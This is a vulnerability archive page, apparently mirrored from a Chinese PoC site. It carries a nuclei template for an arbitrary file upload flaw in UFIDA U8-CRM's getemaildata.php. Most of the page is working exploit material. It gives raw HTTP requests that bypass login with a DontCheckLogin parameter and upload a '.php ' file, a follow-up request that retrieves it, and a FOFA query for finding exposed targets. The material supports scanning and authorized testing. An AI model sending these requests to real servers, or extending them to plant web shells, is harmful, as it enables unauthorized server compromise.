---
title: 'yonyou-u8-crm-fileupload: UFIDA U8-CRM getemaildata - Arbitary File Upload'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: UFIDA U8-CRM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/Kza14rHldHeQpo9tXqPQ9XknpHjkQnXxam-lZ5BjX-s8MgSusUsm-K5aoKaNmfWwvxFL9hS95mANnCMaU1MkT5CbPwJd97MbL8vHrCYY2V293NfdcRYuHfY9fOm2qA
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-fileupload.yaml
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-crm-import-file-upload.yaml
- https://github.com/fliggyaa/fscanpoc
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://s4e.io/tools/ufida-u8-crm-arbitrary-file-upload
- https://github.com/projectdiscovery/nuclei-templates
---

# yonyou-u8-crm-fileupload: UFIDA U8-CRM getemaildata - Arbitary File Upload

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Kza14rHldHeQpo9tXqPQ9XknpHjkQnXxam-lZ5BjX-s8MgSusUsm-K5aoKaNmfWwvxFL9hS95mANnCMaU1MkT5CbPwJd97MbL8vHrCYY2V293NfdcRYuHfY9fOm2qA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：UFIDA U8-CRM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an arbitrary file upload vulnerability in the getemaildata.php file of UFIDA U8 CRM customer relationship management system. An attacker can obtain server permissions through the vulnerability and attack the server.

## PoC

```yaml
id: yonyou-u8-crm-fileupload

info:
  name: UFIDA U8-CRM getemaildata - Arbitary File Upload
  author: SleepingBag945,pussycat0x
  severity: critical
  description: |
    There is an arbitrary file upload vulnerability in the getemaildata.php file of UFIDA U8 CRM customer relationship management system. An attacker can obtain server permissions through the vulnerability and attack the server.
  classification:
    cwe-id: CWE-434
  metadata:
    verified: true
    max-request: 2
    fofa-query: body="用友U8CRM"
  tags: yonyou,file-upload,u8-crm,intrusive,vuln

http:
  - raw:
      - |
        POST /ajax/getemaildata.php?DontCheckLogin=1 HTTP/1.1
        Host: {{Hostname}}
        Content-Length: 300
        Cache-Control: max-age=0
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
        Origin: null
        Upgrade-Insecure-Requests: 1
        User-Agent: Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/45.0.2454.93 Safari/537.36
        Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryAVuAKsvesmnWtgEP
        Accept-Encoding: gzip, deflate
        Accept-Language: zh-CN,zh;q=0.8
        Cookie: PHPSESSID=ibru7pqnplhi720caq0ev8uvt0

        ------WebKitFormBoundaryAVuAKsvesmnWtgEP
        Content-Disposition: form-data; name="file"; filename="%s.php "
        Content-Type: application/octet-stream

        {{randstr}}
        ------WebKitFormBoundaryAVuAKsvesmnWtgEP
        Content-Disposition: form-data; name="upload"

        upload
        ------WebKitFormBoundaryAVuAKsvesmnWtgEP--
      - |
        GET /tmpfile/{{path}}.tmp.mht HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - "status_code_1==200 && status_code_2==200"
          - "contains(body_2, '{{randstr}}')"
        condition: and

    extractors:
      - type: regex
        part: body_1
        internal: true
        name: path
        group: 1
        regex:
          - '([a-zA-Z0-9]+)\.tmp\.mht'
# digest: 4b0a00483046022100ae78d60f724300e3633a841a4b685b9168c48d7337ffc4f98c7fdd292b4f53ba02210094df4341ed60b3eee41ef109fb3aed4db69dfa6790834a8a58437f04b0bdb826:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_yonyou-u8-crm-fileupload-ufida-u8-crm-getemaildata-arbitary-file-upload.yaml`](../../pocs/2025/2025_yonyou-u8-crm-fileupload-ufida-u8-crm-getemaildata-arbitary-file-upload.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/yonyou/yonyou-u8-crm-fileupload.yaml
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-crm-import-file-upload.yaml
- https://github.com/fliggyaa/fscanpoc
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://s4e.io/tools/ufida-u8-crm-arbitrary-file-upload
- https://github.com/projectdiscovery/nuclei-templates
